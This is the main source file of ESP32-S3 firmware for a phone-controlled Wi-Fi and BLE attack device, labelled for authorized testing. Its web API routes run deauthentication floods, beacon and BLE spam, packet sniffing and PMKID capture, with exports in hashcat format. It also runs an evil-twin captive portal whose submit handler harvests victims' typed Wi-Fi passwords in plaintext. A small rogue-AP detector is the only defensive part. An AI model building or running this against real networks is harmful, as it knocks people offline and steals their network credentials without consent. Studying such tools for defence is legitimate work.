/*
 * ESP32-S3 Recon Panel  —  phone-controlled Wi-Fi/BLE security-testing tool
 * ---------------------------------------------------------------------------
 *   USB-C  = power only (from a phone / power bank)
 *   Wi-Fi  = the phone joins the board's SoftAP and opens http://192.168.4.1
 *
 *   Phase 1  Recon   : AP + async web panel + Wi-Fi scanner
 *   Phase 2  Attack  : beacon spam, deauth, sniffer           (net_raw)
 *   Phase 3  Portal  : captive evil-portal + credential capture (portal)
 *   Phase 4  BLE     : BLE scan + beacon spam                 (ble_ops)
 *   Phase 5  Polish  : multi-tab UI, LittleFS logging, versioning
 *
 * FOR AUTHORIZED SECURITY TESTING / LAB USE ONLY.
 */
#include <Arduino.h>
#include <WiFi.h>
#include <ESPAsyncWebServer.h>
#include <ArduinoJson.h>

#include "config.h"
#include "webpage.h"
#include "net_raw.h"
#include "portal.h"
#include "ble_ops.h"
#include "eviltwin.h"
#include "pmkid.h"
#include "wids.h"
#include "esp_wifi.h"
#include "esp_wifi_ap_get_sta_list.h"

static const IPAddress AP_IP(192, 168, 4, 1);
static const IPAddress AP_MASK(255, 255, 255, 0);
AsyncWebServer server(80);
static uint32_t bootMillis = 0;

// ---- helpers ----
static String qp(AsyncWebServerRequest* r, const char* k, const String& def = "") {
  if (r->hasParam(k)) return r->getParam(k)->value();
  return def;
}

static String infoJson() {
  JsonDocument doc;
  doc["chip"]     = ESP.getChipModel();
  doc["cores"]    = ESP.getChipCores();
  doc["cpuMHz"]   = ESP.getCpuFreqMHz();
  doc["freeHeap"] = ESP.getFreeHeap();
  doc["psramMB"]  = ESP.getPsramSize() / (1024 * 1024);
  doc["apSSID"]   = WiFi.softAPSSID();
  doc["apIP"]     = WiFi.softAPIP().toString();
  doc["clients"]  = WiFi.softAPgetStationNum();
  doc["uptime"]   = (millis() - bootMillis) / 1000;
  doc["fw"]       = FW_VERSION;
  String out; serializeJson(doc, out); return out;
}

static String encName(wifi_auth_mode_t m) {
  switch (m) {
    case WIFI_AUTH_OPEN: return "OPEN"; case WIFI_AUTH_WEP: return "WEP";
    case WIFI_AUTH_WPA_PSK: return "WPA"; case WIFI_AUTH_WPA2_PSK: return "WPA2";
    case WIFI_AUTH_WPA_WPA2_PSK: return "WPA/2"; case WIFI_AUTH_WPA3_PSK: return "WPA3";
    case WIFI_AUTH_WPA2_WPA3_PSK: return "WPA2/3"; case WIFI_AUTH_WPA2_ENTERPRISE: return "WPA2-E";
    default: return "?";
  }
}
static String scanResultsJson(int n) {
  JsonDocument doc; doc["status"] = "done"; doc["count"] = n;
  JsonArray arr = doc["networks"].to<JsonArray>();
  for (int i = 0; i < n; i++) {
    JsonObject o = arr.add<JsonObject>();
    String s = WiFi.SSID(i);
    o["ssid"] = s.length() ? s : String("<hidden>");
    o["bssid"] = WiFi.BSSIDstr(i); o["rssi"] = WiFi.RSSI(i);
    o["ch"] = WiFi.channel(i); o["enc"] = encName(WiFi.encryptionType(i));
  }
  String out; serializeJson(doc, out); return out;
}

static void sendJson(AsyncWebServerRequest* r, const String& s) {
  r->send(200, "application/json", s);
}
static void ok(AsyncWebServerRequest* r, bool good = true) {
  r->send(200, "application/json", good ? "{\"ok\":true}" : "{\"ok\":false}");
}

// Map a captive-portal client's IP back to its station MAC (for evil-twin evidence).
static String stationMacForIp(const IPAddress& ip) {
  wifi_sta_list_t wl;
  wifi_sta_mac_ip_list_t ml;
  if (esp_wifi_ap_get_sta_list(&wl) == ESP_OK &&
      esp_wifi_ap_get_sta_list_with_ip(&wl, &ml) == ESP_OK) {
    for (int i = 0; i < ml.num; i++)
      if (ml.sta[i].ip.addr == (uint32_t)ip) return macToStr(ml.sta[i].mac);
  }
  return String("00:00:00:00:00:00");
}

// ---- clientless PMKID capture ----
// Promiscuous-sniff the target AP's EAPOL message 1 (which carries the PMKID on
// PMKID-caching APs) while deauthing its clients so they re-associate and the AP
// re-emits M1. We hear the AP's M1 reliably, so this is far more dependable than
// full-handshake capture. Deauth auto-stops the moment a PMKID is captured.
#define PMKID_WINDOW_MS 75000UL          // aggressive-deauth window, then release the channel
static bool     s_pmkidOn = false;
static bool     s_pmkidPending = false;  // start requested from the HTTP task, armed in loop
static String   s_pmkidSsid, s_pmkidBssid;
static uint8_t  s_pmkidCh = 1;
static uint32_t s_pmkidUntil = 0;

static void pmkidSnifferCb(void* buf, wifi_promiscuous_pkt_type_t) {
  auto* p = (wifi_promiscuous_pkt_t*)buf;
  pmkidFeed(p->payload, p->rx_ctrl.sig_len);
}

// Called from the AsyncTCP HTTP handler: validate cheaply and DEFER the radio
// work to pmkidBegin() in the loop task. Running esp_wifi_*/deauth/WiFi.softAP*
// (via etStop) inside the async web-server task risks watchdog/LoadProhibited.
static bool pmkidStart(const String& bssid, const String& ssid, uint8_t ch) {
  uint8_t mac[6];
  if (!parseMac(bssid, mac)) return false;
  if (ch == 0 || ch > 14) return false;
  if (ssid.length() == 0 || ssid.length() > 32) return false;
  s_pmkidSsid = ssid; s_pmkidBssid = bssid; s_pmkidCh = ch;
  s_pmkidPending = true;
  return true;
}

// Runs in the loop task: claim the radio from the other modes and arm capture.
static void pmkidBegin() {
  etStop();                                    // don't fight the evil-twin for the radio
  snifferStop();                               // release any general-sniffer promiscuous cb
  beaconStop();                                // free the AP airtime / channel
  pmkidReset();
  // No BSSID filter: on a mesh the deauthed client may re-associate to a SIBLING
  // node (same SSID, different BSSID), whose M1 still yields a valid PMKID. The
  // captured record carries the real AP MAC, so the operator sees which node.
  pmkidSetTarget(nullptr);
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(pmkidSnifferCb);
  esp_wifi_set_promiscuous(true);
  esp_wifi_set_channel(s_pmkidCh, WIFI_SECOND_CHAN_NONE);
  deauthSetInterval(0);                          // aggressive: force many re-associations so the
  deauthStart(s_pmkidBssid, s_pmkidCh, "", 0);  // AP re-emits M1 (this is what generates PMKIDs)
  s_pmkidUntil = millis() + PMKID_WINDOW_MS;
  s_pmkidOn = true;
}

static void pmkidStop() {
  s_pmkidPending = false;                       // cancel a not-yet-armed request too
  if (!s_pmkidOn) return;
  deauthStop();
  deauthSetInterval(100);
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_channel(AP_CHANNEL, WIFI_SECOND_CHAN_NONE);
  s_pmkidOn = false;
}

static void pmkidTick() {
  if (s_pmkidPending) { s_pmkidPending = false; pmkidBegin(); }
  if (!s_pmkidOn) return;
  // Stop the aggressive deauth the instant a PMKID is caught, or when the window
  // ends — either way the channel is released so the control panel becomes
  // reachable again. Promiscuous stays on so a late M1 can still be parsed.
  if ((pmkidHave() || (s_pmkidUntil && millis() > s_pmkidUntil)) && deauthRunning())
    deauthStop();
}

static String pmkidStatusJson() {
  String o = "{";
  o += "\"running\":" + String(s_pmkidOn ? "true" : "false") + ",";
  o += "\"ssid\":\"" + s_pmkidSsid + "\",";
  o += "\"bssid\":\"" + s_pmkidBssid + "\",";
  o += "\"ch\":" + String(s_pmkidCh) + ",";
  o += "\"m1seen\":" + String(pmkidM1Seen()) + ",";
  o += "\"captured\":" + String(pmkidHave() ? "true" : "false");
  if (pmkidHave()) {
    const PmkidCap& c = pmkidGet();
    char h[33]; for (int i = 0; i < 16; i++) sprintf(h + 2 * i, "%02x", c.pmkid[i]);
    o += ",\"pmkid\":\"" + String(h) + "\"";
    o += ",\"ap\":\"" + macToStr(c.apMac) + "\"";
    o += ",\"sta\":\"" + macToStr(c.staMac) + "\"";
  }
  o += "}";
  return o;
}

// ---- Rogue-AP / Evil-Twin detector (WIDS) ----
// Runs over the last completed Wi-Fi scan (trigger /api/scan first). Returns the
// alerts from widsAnalyze() plus the per-alert BSSID list so the operator sees
// exactly which access points collide on a name.
static String widsAnalyzeJson() {
  int n = WiFi.scanComplete();
  if (n == WIFI_SCAN_RUNNING) return String("{\"status\":\"running\"}");
  if (n < 0)                  return String("{\"status\":\"idle\"}");

  static WidsAp  aps[48];
  static WidsAlert al[24];
  int m = n > 48 ? 48 : n;
  for (int i = 0; i < m; i++) {
    String s = WiFi.SSID(i);
    strncpy(aps[i].ssid, s.c_str(), sizeof(aps[i].ssid) - 1); aps[i].ssid[sizeof(aps[i].ssid)-1]=0;
    strncpy(aps[i].bssid, WiFi.BSSIDstr(i).c_str(), sizeof(aps[i].bssid) - 1); aps[i].bssid[sizeof(aps[i].bssid)-1]=0;
    aps[i].enc = (uint8_t)WiFi.encryptionType(i);   // WIFI_AUTH_OPEN == 0
    aps[i].rssi = (int8_t)WiFi.RSSI(i);
    aps[i].ch = (uint8_t)WiFi.channel(i);
  }
  int na = widsAnalyze(aps, m, al, 24);

  String o = "{\"status\":\"done\",\"scanned\":" + String(m) + ",\"alerts\":[";
  for (int a = 0; a < na; a++) {
    if (a) o += ",";
    o += "{\"ssid\":\"" + String(al[a].ssid) + "\",\"kind\":\"" + String(al[a].kind) +
         "\",\"sev\":" + String(al[a].sev) + ",\"count\":" + String(al[a].count) + ",\"bssids\":[";
    bool first = true;
    for (int i = 0; i < m; i++) {
      if (strcmp(aps[i].ssid, al[a].ssid) != 0) continue;
      if (!first) o += ","; first = false;
      o += "{\"bssid\":\"" + String(aps[i].bssid) + "\",\"enc\":\"" +
           encName(WiFi.encryptionType(i)) + "\",\"ch\":" + String(aps[i].ch) +
           ",\"rssi\":" + String(aps[i].rssi) + "}";
    }
    o += "]}";
  }
  o += "]}";
  return o;
}

// Serve the panel by streaming it from flash in chunks. A single
// r->send(200,"text/html",INDEX_HTML) tries to copy the whole ~35KB page into
// one contiguous heap String; once the page grew (radar UI) that allocation
// started failing under Wi-Fi/AsyncTCP heap fragmentation and the server sent an
// empty body (Content-Length: 0). beginChunkedResponse pulls ~1.4KB slices
// straight from PROGMEM, so no large allocation is needed.
static void sendIndex(AsyncWebServerRequest* r) {
  static const size_t len = strlen_P(INDEX_HTML);
  AsyncWebServerResponse* res = r->beginChunkedResponse("text/html",
    [](uint8_t* buf, size_t maxLen, size_t index) -> size_t {
      size_t remaining = len - index;
      size_t n = remaining < maxLen ? remaining : maxLen;
      memcpy_P(buf, INDEX_HTML + index, n);
      return n;
    });
  r->send(res);
}

static void setupRoutes() {
  // ---- panel ----
  server.on("/panel", HTTP_GET, [](AsyncWebServerRequest* r){ sendIndex(r); });
  server.on("/", HTTP_GET, [](AsyncWebServerRequest* r){
    if (portalRunning()) r->send(200, "text/html", portalPageRendered());
    else                 sendIndex(r);
  });

  // ---- recon ----
  server.on("/api/info", HTTP_GET, [](AsyncWebServerRequest* r){ sendJson(r, infoJson()); });
  // NOTE: ESPAsyncWebServer matches string URIs as "backward compatible"
  // (exact OR prefix + "/"), so "/api/scan" would also swallow
  // "/api/scan/results". The more specific route MUST be registered first.
  server.on("/api/scan/results", HTTP_GET, [](AsyncWebServerRequest* r){
    int n = WiFi.scanComplete();
    if (n == WIFI_SCAN_RUNNING) { sendJson(r,"{\"status\":\"running\"}"); return; }
    if (n < 0) { sendJson(r,"{\"status\":\"idle\"}"); return; }
    sendJson(r, scanResultsJson(n));
  });
  server.on("/api/scan", HTTP_GET, [](AsyncWebServerRequest* r){
    if (WiFi.scanComplete() == WIFI_SCAN_RUNNING) { sendJson(r,"{\"status\":\"running\"}"); return; }
    WiFi.scanDelete(); WiFi.scanNetworks(true, true); sendJson(r,"{\"status\":\"started\"}");
  });

  // ---- attack (Phase 2) ----
  server.on("/api/beacon/start", HTTP_GET, [](AsyncWebServerRequest* r){
    beaconStart(qp(r,"ssids"), qp(r,"secs","0").toInt()); ok(r);
  });
  server.on("/api/beacon/stop", HTTP_GET, [](AsyncWebServerRequest* r){ beaconStop(); ok(r); });
  server.on("/api/deauth/start", HTTP_GET, [](AsyncWebServerRequest* r){
    bool good = deauthStart(qp(r,"bssid"), qp(r,"ch","1").toInt(), qp(r,"client"), qp(r,"secs","20").toInt());
    ok(r, good);
  });
  server.on("/api/deauth/stop", HTTP_GET, [](AsyncWebServerRequest* r){ deauthStop(); ok(r); });
  server.on("/api/sniffer/start", HTTP_GET, [](AsyncWebServerRequest* r){
    // the general sniffer owns the promiscuous callback + channel hopping, so it
    // would silently break an in-progress evil-twin / PMKID capture — stop them.
    etStop(); pmkidStop();
    snifferStart(qp(r,"ch","0").toInt(), qp(r,"secs","30").toInt()); ok(r);
  });
  server.on("/api/sniffer/stop", HTTP_GET, [](AsyncWebServerRequest* r){ snifferStop(); ok(r); });
  server.on("/api/sniffer/stats", HTTP_GET, [](AsyncWebServerRequest* r){ sendJson(r, snifferStatsJson()); });

  // ---- recon radar: per-BSSID client count (deep scan) ----
  server.on("/api/recon/clients/start", HTTP_GET, [](AsyncWebServerRequest* r){
    // shares the promiscuous radio with sniffer/evil-twin/PMKID — stop them first
    etStop(); pmkidStop();
    apClientsStart(qp(r,"secs","12").toInt()); ok(r);
  });
  server.on("/api/recon/clients", HTTP_GET, [](AsyncWebServerRequest* r){ sendJson(r, apClientsJson()); });
  server.on("/api/attack/status", HTTP_GET, [](AsyncWebServerRequest* r){
    JsonDocument d;
    d["beacon"]=beaconRunning(); d["beaconN"]=beaconCount();
    d["deauth"]=deauthRunning(); d["deauthSent"]=deauthSent();
    String out; serializeJson(d,out); sendJson(r,out);
  });

  // ---- portal (Phase 3) ----
  server.on("/api/portal/start", HTTP_GET, [](AsyncWebServerRequest* r){
    // defer the softAP reconfig + delay to the loop task (portalTick)
    ok(r, portalRequestStart(qp(r,"ssid"), qp(r,"tmpl","router")));
  });
  server.on("/api/portal/stop", HTTP_GET, [](AsyncWebServerRequest* r){ portalStop(); ok(r); });
  server.on("/api/portal/creds", HTTP_GET, [](AsyncWebServerRequest* r){ sendJson(r, portalCredsJson()); });
  server.on("/api/portal/clear", HTTP_GET, [](AsyncWebServerRequest* r){ portalClearCreds(); ok(r); });
  // Victim submits the captive-portal page here. During an evil-twin run the
  // typed Wi-Fi password is harvested in PLAINTEXT (and verified against the
  // captured real-AP handshake); otherwise it is a standalone portal capture.
  server.on("/portal/submit", HTTP_POST, [](AsyncWebServerRequest* r){
    String u = r->hasParam("u", true) ? r->getParam("u", true)->value() : "";
    String p = r->hasParam("p", true) ? r->getParam("p", true)->value() : "";
    String ua = r->hasHeader("User-Agent") ? r->getHeader("User-Agent")->value() : "";
    IPAddress vip = r->client()->remoteIP();
    if (etPhase() != ET_IDLE) etHarvest(stationMacForIp(vip), p);
    else                      portalCapture(vip.toString(), u, p, ua);
    r->send(200, "text/html", portalDoneHtml());
  });

  // ---- BLE (Phase 4) ----
  server.on("/api/ble/scan/start", HTTP_GET, [](AsyncWebServerRequest* r){ bleScanStart(qp(r,"secs","10").toInt()); ok(r); });
  server.on("/api/ble/scan/stop", HTTP_GET, [](AsyncWebServerRequest* r){ bleScanStop(); ok(r); });
  server.on("/api/ble/scan/results", HTTP_GET, [](AsyncWebServerRequest* r){ sendJson(r, bleScanJson()); });
  server.on("/api/ble/spam/start", HTTP_GET, [](AsyncWebServerRequest* r){ bleSpamStart(qp(r,"secs","0").toInt()); ok(r); });
  server.on("/api/ble/spam/stop", HTTP_GET, [](AsyncWebServerRequest* r){ bleSpamStop(); ok(r); });
  server.on("/api/ble/status", HTTP_GET, [](AsyncWebServerRequest* r){
    JsonDocument d; d["spam"]=bleSpamRunning(); d["spamSent"]=bleSpamSent(); d["scan"]=bleScanRunning();
    String out; serializeJson(d,out); sendJson(r,out);
  });

  // ---- Evil Twin (coordinated; Phase: proof) ----
  // specific routes before the generic /api/eviltwin/evidence (prefix match)
  server.on("/api/eviltwin/evidence/clear", HTTP_GET, [](AsyncWebServerRequest* r){ etEvidenceClear(); ok(r); });
  server.on("/api/eviltwin/evidence.csv", HTTP_GET, [](AsyncWebServerRequest* r){
    static char buf[4096];
    size_t n = etEvidenceCsv(buf, sizeof(buf));
    AsyncWebServerResponse* res = r->beginResponse(200, "text/csv", (const uint8_t*)buf, n);
    res->addHeader("Content-Disposition", "attachment; filename=evidence.csv");
    r->send(res);
  });
  server.on("/api/eviltwin/evidence.hc22000", HTTP_GET, [](AsyncWebServerRequest* r){
    static uint8_t buf[6144];
    size_t n = etEvidenceHc22000(buf, sizeof(buf));
    AsyncWebServerResponse* res = r->beginResponse(200, "text/plain", buf, n);
    res->addHeader("Content-Disposition", "attachment; filename=evidence.hc22000");
    r->send(res);
  });
  server.on("/api/eviltwin/evidence", HTTP_GET, [](AsyncWebServerRequest* r){ sendJson(r, etEvidenceJson()); });
  server.on("/api/eviltwin/verify", HTTP_GET, [](AsyncWebServerRequest* r){
    int n = etVerify(qp(r,"pass"));
    r->send(200, "application/json", "{\"ok\":true,\"correct\":" + String(n) + "}");
  });
  server.on("/api/eviltwin/start", HTTP_GET, [](AsyncWebServerRequest* r){
    pmkidStop();                 // claim the radio from a PMKID run if one is active
    bool good = etStart(qp(r,"bssid"), qp(r,"ssid"), qp(r,"ch","0").toInt());
    ok(r, good);
  });
  server.on("/api/eviltwin/stop", HTTP_GET, [](AsyncWebServerRequest* r){ etStop(); ok(r); });
  server.on("/api/eviltwin/status", HTTP_GET, [](AsyncWebServerRequest* r){ sendJson(r, etStatusJson()); });

  // ---- clientless PMKID ----
  server.on("/api/pmkid/start", HTTP_GET, [](AsyncWebServerRequest* r){
    bool good = pmkidStart(qp(r,"bssid"), qp(r,"ssid"), qp(r,"ch","0").toInt());
    ok(r, good);
  });
  server.on("/api/pmkid/stop", HTTP_GET, [](AsyncWebServerRequest* r){ pmkidStop(); ok(r); });
  server.on("/api/pmkid/export.hc22000", HTTP_GET, [](AsyncWebServerRequest* r){
    static uint8_t buf[256];
    size_t n = pmkidHc22000(s_pmkidSsid.c_str(), buf, sizeof(buf));
    AsyncWebServerResponse* res = r->beginResponse(200, "text/plain", buf, n);
    res->addHeader("Content-Disposition", "attachment; filename=pmkid.hc22000");
    r->send(res);
  });
  server.on("/api/pmkid/status", HTTP_GET, [](AsyncWebServerRequest* r){ sendJson(r, pmkidStatusJson()); });

  // ---- defense: rogue-AP / evil-twin detector ----
  server.on("/api/wids", HTTP_GET, [](AsyncWebServerRequest* r){ sendJson(r, widsAnalyzeJson()); });

  // ---- captive-portal catch-all ----
  server.onNotFound([](AsyncWebServerRequest* r){
    if (portalRunning()) r->send(200, "text/html", portalPageRendered());
    else                 r->send(404, "text/plain", "404");
  });
}

#ifndef PIO_UNIT_TESTING   // excluded during on-device Unity tests
void setup() {
  Serial.begin(115200);
  delay(200);
  bootMillis = millis();
  Serial.printf("\n[*] %s v%s booting...\n", FW_NAME, FW_VERSION);

  portalInit();                        // LittleFS

  WiFi.mode(WIFI_AP_STA);
  WiFi.softAPConfig(AP_IP, AP_IP, AP_MASK);
  if (strlen(AP_PASS_DEFAULT) >= 8) WiFi.softAP(AP_SSID_DEFAULT, AP_PASS_DEFAULT, AP_CHANNEL);
  else                              WiFi.softAP(AP_SSID_DEFAULT);
  Serial.printf("[+] AP \"%s\"  http://%s\n", AP_SSID_DEFAULT, WiFi.softAPIP().toString().c_str());

  rawInit();
  bleInit();                           // BLE controller (coexists with Wi-Fi)

  setupRoutes();
  server.begin();
  Serial.println("[+] HTTP server on :80  —  open http://192.168.4.1");
}

void loop() {
  rawTick();      // beacon/deauth/sniffer timers + frame TX
  portalTick();   // captive DNS
  bleTick();      // BLE spam cycling
  etTick();       // evil-twin phase state machine
  pmkidTick();    // stop deauth once a PMKID is captured
  delay(5);
}
#endif // PIO_UNIT_TESTING
